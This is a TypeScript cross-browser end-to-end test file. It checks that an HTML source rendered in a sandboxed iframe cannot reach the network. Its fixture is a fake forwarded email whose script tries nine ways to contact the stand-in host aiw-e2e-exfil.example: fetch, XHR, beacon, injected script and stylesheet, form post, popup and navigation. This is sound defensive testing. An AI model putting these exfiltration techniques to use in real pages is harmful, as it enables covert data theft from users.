import { type Browser, test } from "@e2e-dev/web"
import { type App, expect, type Screen } from "e2e"
import { artifactIdOf, openFile, openHtmlSession, serveSourceBody, sourceBody, VP_EMAIL } from "./support/html-formats"

// H2: a source must not reach the network. The page's frame-src 'none' header
// blocks the frame's own navigation, and the frame CSP and sandbox block the
// rest. Run in Chromium, Firefox and WebKit (`--target`, see e2e.config.ts):
// architecture/source-html-v1.md asks for both entries, a document load of the
// workspace and a client-side transition into it from another page.
const EXFIL = "https://aiw-e2e-exfil.example"

// Every way out a script has, then the frame navigates itself. Pack review
// refuses this source (source_network); the route serves it as if it passed.
const EXFILTRATING = sourceBody(
  "Forwarded: Q3 West",
  "<h1>Forwarded: Q3 West</h1><p>The VP asks for a read before Thursday.</p>",
  `const out = ${JSON.stringify(EXFIL)};
const ways = [
  () => fetch(out + "/fetch").catch(() => {}),
  () => { const request = new XMLHttpRequest(); request.open("GET", out + "/xhr"); request.send(); },
  () => { new Image().src = out + "/image"; },
  () => navigator.sendBeacon(out + "/beacon", "x"),
  () => { const script = document.createElement("script"); script.src = out + "/script.js"; document.head.append(script); },
  () => { const link = document.createElement("link"); link.rel = "stylesheet"; link.href = out + "/style.css"; document.head.append(link); },
  () => { const form = document.createElement("form"); form.method = "post"; form.action = out + "/form"; document.body.append(form); form.submit(); },
  () => window.open(out + "/popup"),
  () => { top.location.href = out + "/top"; },
];
for (const way of ways) { try { way(); } catch {} }
parent.postMessage({ type: "e2e:attempted" }, "*");
setTimeout(() => { parent.postMessage({ type: "e2e:navigating" }, "*"); location.href = out + "/frame"; }, 200);`,
)

// Records every request to the outside host; none may leave the frame. The
// page itself can reach it, which proves the route sees such a request.
async function watchOutside(browser: Browser) {
  const requests: string[] = []
  await browser.route(/^https:\/\/aiw-e2e-exfil\.example\//, async (route) => {
    requests.push(new URL(route.request.url).pathname)
    await route.fulfill({ status: 204 })
  })
  return requests
}

// Counts the fixture's messages in the page by type (the app drops them).
const countMessages = (browser: Browser) =>
  browser.evaluate(() => {
    const page = window as unknown as { e2eMessages?: Record<string, number> }
    if (page.e2eMessages === undefined) {
      const counts: Record<string, number> = {}
      page.e2eMessages = counts
      window.addEventListener("message", (event) => {
        const type = (event.data as { type?: unknown } | null)?.type
        if (typeof type === "string" && type.startsWith("e2e:")) counts[type] = (counts[type] ?? 0) + 1
      })
    }
    return true
  })
const messages = (browser: Browser, type: string) =>
  browser.evaluate((type: string) => (window as unknown as { e2eMessages?: Record<string, number> }).e2eMessages?.[type] ?? 0, type)

async function expectBlocked(app: App, screen: Screen, browser: Browser, requests: string[], workspaceUrl: string) {
  await countMessages(browser)
  const { viewer } = await openFile(screen, VP_EMAIL)
  await expect.poll(() => messages(browser, "e2e:attempted"), { timeout: 30_000, message: "the source's script ran" }).toBeGreaterThan(0)
  await expect.poll(() => messages(browser, "e2e:navigating"), { timeout: 30_000, message: "the frame navigated" }).toBeGreaterThan(0)
  // The page's own request reaches the route, after any the frame sent.
  const control = await browser.evaluate((url: string) => fetch(url, { mode: "no-cors" }).then(() => "answered", () => "failed"), `${EXFIL}/control`)
  expect(control).toBe("answered")
  expect(requests).toEqual(["/control"])
  expect(await browser.url()).toBe(workspaceUrl)
  await expect(viewer.getByRole("heading", VP_EMAIL)).toBeVisible()
  await app.screenshot("source-navigation-blocked")
  // The frame stays under app control. Chromium shows an error page in the
  // frame, which has no bridge, so the app resets the frame to the source (the
  // source runs, and is blocked, again) until H20's state. WebKit cancels the
  // navigation: the source stays, and its bridge still answers.
  const engine = await browser.evaluate(() => (/Firefox\//.test(navigator.userAgent) ? "firefox" : /Chrome\//.test(navigator.userAgent) ? "chromium" : "webkit"))
  if (engine === "chromium") {
    await expect(viewer.getByRole("status").filter({ hasText: "This source didn’t open, please reload." })).toBeVisible({ timeout: 30_000 })
    expect(await messages(browser, "e2e:attempted")).toBeGreaterThanOrEqual(3)
  } else {
    const frame = browser.frameLocator(`iframe[title="${VP_EMAIL}"]`)
    await screen.getByRole("button", "Switch to dark theme").click()
    await expect(frame.locator("html")).toHaveAttribute("data-theme", "dark")
    await expect(frame.getByRole("heading", "Forwarded: Q3 West")).toBeVisible()
    expect(await messages(browser, "e2e:attempted")).toBe(1)
  }
  await app.screenshot(`source-navigation-frame-${engine}`)
  expect(requests).toEqual(["/control"])
}

test("a source that navigates or fetches out reaches no network when the workspace loads as a document", { tags: ["html-formats", "cross-browser"], timeout: 180_000 }, async ({ app, screen, browser }) => {
  const { sessionId } = await openHtmlSession(app, browser)
  const requests = await watchOutside(browser)
  await serveSourceBody(browser, await artifactIdOf(app, browser, sessionId, VP_EMAIL), EXFILTRATING)
  await browser.reload()
  await expectBlocked(app, screen, browser, requests, await browser.url())
})

test("a source that navigates or fetches out reaches no network after a client-side transition into the workspace", { tags: ["html-formats", "cross-browser"], timeout: 180_000 }, async ({ app, screen, browser }) => {
  const { sessionId } = await openHtmlSession(app, browser)
  const workspaceUrl = await browser.url()
  const requests = await watchOutside(browser)
  await serveSourceBody(browser, await artifactIdOf(app, browser, sessionId, VP_EMAIL), EXFILTRATING)

  // The first document is another candidate page; the app router then renders
  // the workspace in it, as Begin Task 2 does from the feedback page.
  await app.open("/link-unavailable")
  await expect(screen.getByRole("heading", "This link has expired or been used")).toBeVisible({ timeout: 60_000 })
  const firstDocument = await browser.evaluate(() => {
    ;(window as unknown as { e2eFirstDocument: boolean }).e2eFirstDocument = true
    return location.pathname
  })
  await browser.evaluate((path: string) => {
    ;(window as unknown as { next: { router: { push: (href: string) => void } } }).next.router.push(path)
    return true
  }, new URL(workspaceUrl).pathname + new URL(workspaceUrl).search)
  await expect(screen.getByRole("complementary", "Files & activity")).toBeVisible({ timeout: 60_000 })
  expect(await browser.evaluate(() => ({
    kept: (window as unknown as { e2eFirstDocument?: boolean }).e2eFirstDocument === true,
    document: new URL((performance.getEntriesByType("navigation")[0] as PerformanceNavigationTiming).name).pathname,
  }))).toEqual({ kept: true, document: firstDocument })
  await expectBlocked(app, screen, browser, requests, workspaceUrl)
})
